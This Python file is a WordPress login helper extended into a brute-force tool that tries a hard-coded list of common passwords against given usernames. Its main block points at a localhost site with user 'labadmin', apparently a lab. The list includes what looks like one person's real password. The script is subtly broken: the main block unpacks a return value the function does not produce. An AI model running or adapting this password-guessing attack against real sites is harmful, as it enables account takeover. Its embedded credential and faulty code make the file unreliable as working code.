"""Authenticate against a WordPress site and return the resulting session cookies."""

import logging

import httpx

logger = logging.getLogger(__name__)

LOGIN_PATH = "/wp-login.php"
LOGGED_IN_COOKIE_PREFIX = "wordpress_logged_in_"
COMMON_PASSWORDS = [
    "Osankverma@31012004",
    "123456",
    "password",
    "123456789",
    "12345678",
    "12345",
    "111111",
    "1234567",
    "1234567890",
    "password123",
    "admin",
    "letmein",
    "welcome",
    "monkey",
    "abc123",
    "qwerty",
    "12345678910"
]

class LoginError(Exception):
    """Raised when WordPress login fails or cannot be confirmed."""
    pass

def login(
    target_url: str,
    username: str,
    password: str,
    *,
    timeout: float = 10.0,
) -> httpx.Cookies:
    """Log in to WordPress and return the authenticated session cookies.

    Posts credentials to ``wp-login.php`` the way a browser form would, then
    confirms success by checking for a ``wordpress_logged_in_*`` cookie
    rather than trusting the HTTP status code, since WordPress returns 200
    for both a successful login and a login failure page.

    Args:
        target_url: Base URL of the WordPress site, e.g. "http://localhost:8080".
        username: WordPress username or email.
        password: WordPress password.
        timeout: Request timeout in seconds.

    Returns:
        The session cookies (including the logged-in auth cookie), reusable
        on later requests via ``httpx.get(url, cookies=cookies)``.

    Raises:
        ValueError: If target_url, username or password is empty, or timeout
            is not a positive, finite number.
        LoginError: If the request fails, or WordPress did not confirm a
            logged-in session.
    """
    if not target_url or not target_url.strip():
        raise ValueError("target_url must not be empty")
    if not username or not username.strip():
        raise ValueError("username must not be empty")
    if not password:
        raise ValueError("password must not be empty")
    if timeout <= 0:
        raise ValueError("timeout must be a positive number of seconds")

    base = target_url.rstrip("/")
    login_url = f"{base}{LOGIN_PATH}"

    logger.info("Logging in to %s as %r", login_url, username)

    try:
        with httpx.Client(timeout=timeout, trust_env=False) as client:
            response = client.post(
                login_url,
                data={
                    "log": username,
                    "pwd": password,
                    "testcookie": "1",
                    "redirect_to": f"{base}/wp-admin/",
                },
                follow_redirects=True,
            )
            cookies = client.cookies

    except httpx.TimeoutException as error:
        logger.error("Login request to %s timed out", login_url)
        raise LoginError(f"Login request timed out: {error}") from error
    except httpx.ConnectError as error:
        logger.error("Could not connect to %s", login_url)
        raise LoginError(f"Could not connect to {base}: {error}") from error
    except httpx.InvalidURL as error:
        logger.error("Invalid login URL %r", login_url)
        raise LoginError(f"Invalid target URL: {error}") from error
    except httpx.TooManyRedirects as error:
        logger.error("Too many redirects logging in to %s", login_url)
        raise LoginError(f"Too many redirects: {error}") from error
    except httpx.HTTPError as error:
        logger.error("Login request to %s failed: %s", login_url, error)
        raise LoginError(f"Login request failed: {error}") from error

    logger.info("Login response: HTTP %s from %s", response.status_code, response.url)

    if response.status_code >= 500:
        raise LoginError(
            f"Server error during login (HTTP {response.status_code})"
        )

    logged_in = any(
        name.startswith(LOGGED_IN_COOKIE_PREFIX) for name in cookies.keys()
    )
    if not logged_in:
        logger.warning("No logged-in cookie found; treating login as failed")
        raise LoginError(
            "Login failed: WordPress did not return a logged-in session "
            "(check the username and password)"
        )

    logger.info(
        "Login succeeded; received %d cookie(s): %s",
        len(cookies),
        sorted(cookies.keys()),
    )
    return cookies

def brute_force_login(target_url: str, usernames: list[str]) -> list[str]:
    """Attempt to log in to WordPress using a list of passwords.

    Args:
        target_url: Base URL of the WordPress site, e.g. "http://localhost:8080".
        usernames: List of WordPress usernames or emails.

    Returns:
        A list of usernames for which a successful login was achieved.

    Raises:
        LoginError: If all password attempts fail.
    """
    affected_usernames = []
    for username in usernames:
        for password in COMMON_PASSWORDS:
            try:
                cookies = login(target_url, username, password)
                logger.info("Successfully logged in with password: %r", password)
                affected_usernames.append((cookies, password, username))
                break  # Stop trying passwords for this username after a successful login
            except LoginError as e:
                logger.debug("Login attempt failed with password %r: %s", password, e)
                
    if affected_usernames:
        # Return the list of usernames for which login was successful
        return [username for _, _, username in affected_usernames]

    raise LoginError("All password attempts failed.")


if __name__ == "__main__":    
    try:
        cookies, password = brute_force_login("http://localhost:8080", ["labadmin"])
        print("Successfully logged in! Session cookies:")
        print("Successfully logged in with password: %r", password)
    except LoginError as e:
        print(f"Login failed: {e}")